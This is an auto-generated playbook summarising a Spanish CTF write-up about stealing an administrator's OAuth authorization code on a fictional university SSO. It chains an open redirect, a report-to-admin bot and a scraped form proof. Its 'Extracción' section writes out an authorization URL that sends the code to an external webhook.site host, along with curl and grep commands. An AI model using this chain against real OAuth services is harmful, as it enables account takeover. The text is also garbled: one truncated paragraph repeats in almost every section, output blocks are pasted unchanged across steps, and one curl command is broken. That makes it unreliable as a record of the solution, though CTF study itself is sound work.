# Nobody puts Admin in a corner

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-366405B5D7B4E79E`
> Repository: brunoanc/ahau-ctf-2026-writeups
> Original path: web/nobody_puts_admin_in_a_corner/nobody_puts_admin_in_a_corner.md
> Source: https://github.com/brunoanc/ahau-ctf-2026-writeups/blob/3353491bacd5d51ee07ece74b7aea4c624d7bca8/web/nobody_puts_admin_in_a_corner/nobody_puts_admin_in_a_corner.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Al entrar a la página, el servidor muestra un error indicando que el endpoint solicitado no existe, pero también revela que se trata del servicio de identidad de la Universidad AHAU. Al buscar nombres de rutas comunes, encontré varios endpoints relacionados con autenticación: Primero intenté acceder a /authorize. Al hacer el request sin parámetros, el servidor respondía: Esto significa que tenemos un flujo similar a OAuth, por lo que necesitamos un client_id válido. Después revisé /register, el cual permitía registrar una cuenta institucional mediante los campos name, username, password y password2. Al crear una cuenta, el servidor respondía: Además, proporcionaba la dirección: , pero este d

## Concept

Al entrar a la página, el servidor muestra un error indicando que el endpoint solicitado no existe, pero también revela que se trata del servicio de identidad de la Universidad AHAU. Al buscar nombres de rutas comunes, encontré varios endpoints relacionados con autenticación: Primero intenté acceder a /authorize. Al hacer el request sin parámetros, el servidor respondía: Esto significa que tenemos un flujo similar a OAuth, por lo que necesitamos un client_id válido. Después revisé /register, el cual permitía registrar una cuenta institucional mediante los campos name, username, password y password2. Al crear una cuenta, el servidor respondía: Además, proporcionaba la dirección: , pero este d

## Objective

Reproduce the documented solution for Nobody puts Admin in a corner and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Análisis
- Análisis (command 2)
- Análisis (command 3)
- Extracción

## Tools

curl, python

## Phases

### analysis: Análisis

Al entrar a la página, el servidor muestra un error indicando que el endpoint solicitado no existe, pero también revela que se trata del servicio de identidad de la Universidad AHAU. Al buscar nombres de rutas comunes, encontré varios endpoints relacionados con autenticación: Primero intenté acceder a /authorize. Al hacer el request sin parámetros, el servidor respondía: Esto significa que tenemos un flujo similar a OAuth, por lo que necesitamos un client_id válido. Después revisé /register, el

```bash
/authorize   400
/register    200
/token       405
/userinfo    401
/health      200
```

**Expected:** Si localizas una página o funcionalidad sospechosa, envíanos la URL y el administrador de seguridad la abrirá personalmente para verificarla.
...
academy.ahau.edu:8081
sso.ahau.edu:9080
...
HTTP/1.1 302 FOUND
Location: https://example.com/capture
...
redirect_uri no autorizado
...
{"error":"invalid_client"}
...
HTTP/1.1 302 FOUND
Location: /dashboard
Set-Cookie: portal_session=...

### analysis: Análisis (command 2)

Al entrar a la página, el servidor muestra un error indicando que el endpoint solicitado no existe, pero también revela que se trata del servicio de identidad de la Universidad AHAU. Al buscar nombres de rutas comunes, encontré varios endpoints relacionados con autenticación: Primero intenté acceder a /authorize. Al hacer el request sin parámetros, el servidor respondía: Esto significa que tenemos un flujo similar a OAuth, por lo que necesitamos un client_id válido. Después revisé /register, el

Documented artifact:
Solicitud no válida
La aplicación que solicita acceso no está registrada en el servicio de identidad.
client_id=∅

**Expected:** Si localizas una página o funcionalidad sospechosa, envíanos la URL y el administrador de seguridad la abrirá personalmente para verificarla.
...
academy.ahau.edu:8081
sso.ahau.edu:9080
...
HTTP/1.1 302 FOUND
Location: https://example.com/capture
...
redirect_uri no autorizado
...
{"error":"invalid_client"}
...
HTTP/1.1 302 FOUND
Location: /dashboard
Set-Cookie: portal_session=...

### analysis: Análisis (command 3)

Al entrar a la página, el servidor muestra un error indicando que el endpoint solicitado no existe, pero también revela que se trata del servicio de identidad de la Universidad AHAU. Al buscar nombres de rutas comunes, encontré varios endpoints relacionados con autenticación: Primero intenté acceder a /authorize. Al hacer el request sin parámetros, el servidor respondía: Esto significa que tenemos un flujo similar a OAuth, por lo que necesitamos un client_id válido. Después revisé /register, el

Documented artifact:
Cuenta creada correctamente.
Usuario: testuser987654
Correo asignado: testuser987654@ahau.edu

Ya puedes iniciar sesión desde el Portal del Estudiante.

**Expected:** Si localizas una página o funcionalidad sospechosa, envíanos la URL y el administrador de seguridad la abrirá personalmente para verificarla.
...
academy.ahau.edu:8081
sso.ahau.edu:9080
...
HTTP/1.1 302 FOUND
Location: https://example.com/capture
...
redirect_uri no autorizado
...
{"error":"invalid_client"}
...
HTTP/1.1 302 FOUND
Location: /dashboard
Set-Cookie: portal_session=...

### analysis: Extracción

Para obtener el código del administrador, utilicé como destino externo y construí un authorization request cuyo redirect_uri apuntaba al open redirect: Antes de poder enviarlo al administrador, era necesario generar correctamente el proof del formulario. Como este valor cambia en cada sesión, primero descargué /report guardando la cookie: Después extraje el valor hexadecimal, lo convertí y lo invertí: Finalmente envié el authorization request usando la misma sesión: Esta vez el servidor confirmó

Documented artifact:
http://sso.ahau.edu:9080/authorize?client_id=campus-portal&redirect_uri=http://academy.ahau.edu:8081/out?dest=https://webhook.site/...&state=ADMINCAPTURE&response_type=code

**Expected:** Reporte registrado con referencia AH-SEC.
El administrador de seguridad revisará la URL en breve.
...
HTTP/1.1 302 FOUND
Location: /dashboard
Set-Cookie: portal_session=...

### analysis: Extracción (command 2)

Para obtener el código del administrador, utilicé como destino externo y construí un authorization request cuyo redirect_uri apuntaba al open redirect: Antes de poder enviarlo al administrador, era necesario generar correctamente el proof del formulario. Como este valor cambia en cada sesión, primero descargué /report guardando la cookie: Después extraje el valor hexadecimal, lo convertí y lo invertí: Finalmente envié el authorization request usando la misma sesión: Esta vez el servidor confirmó

```bash
curl -sS \
  --resolve academy.ahau.edu:8081:{target_ip} \
  -c /tmp/report.jar \
  'http://academy.ahau.edu:8081/report' \
/tmp/report.html
```

**Expected:** Reporte registrado con referencia AH-SEC.
El administrador de seguridad revisará la URL en breve.
...
HTTP/1.1 302 FOUND
Location: /dashboard
Set-Cookie: portal_session=...

### analysis: Extracción (command 3)

Para obtener el código del administrador, utilicé como destino externo y construí un authorization request cuyo redirect_uri apuntaba al open redirect: Antes de poder enviarlo al administrador, era necesario generar correctamente el proof del formulario. Como este valor cambia en cada sesión, primero descargué /report guardando la cookie: Después extraje el valor hexadecimal, lo convertí y lo invertí: Finalmente envié el authorization request usando la misma sesión: Esta vez el servidor confirmó

```bash
proof=$(grep -oP 'data-v="\K[0-9a-fA-F]+' /tmp/report.html | xxd -r -p | rev)
```

**Expected:** Reporte registrado con referencia AH-SEC.
El administrador de seguridad revisará la URL en breve.
...
HTTP/1.1 302 FOUND
Location: /dashboard
Set-Cookie: portal_session=...

## Source

- Repository: `brunoanc/ahau-ctf-2026-writeups`
- Path: `web/nobody_puts_admin_in_a_corner/nobody_puts_admin_in_a_corner.md`
- Commit: `3353491bacd5d51ee07ece74b7aea4c624d7bca8`
- URL: https://github.com/brunoanc/ahau-ctf-2026-writeups/blob/3353491bacd5d51ee07ece74b7aea4c624d7bca8/web/nobody_puts_admin_in_a_corner/nobody_puts_admin_in_a_corner.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
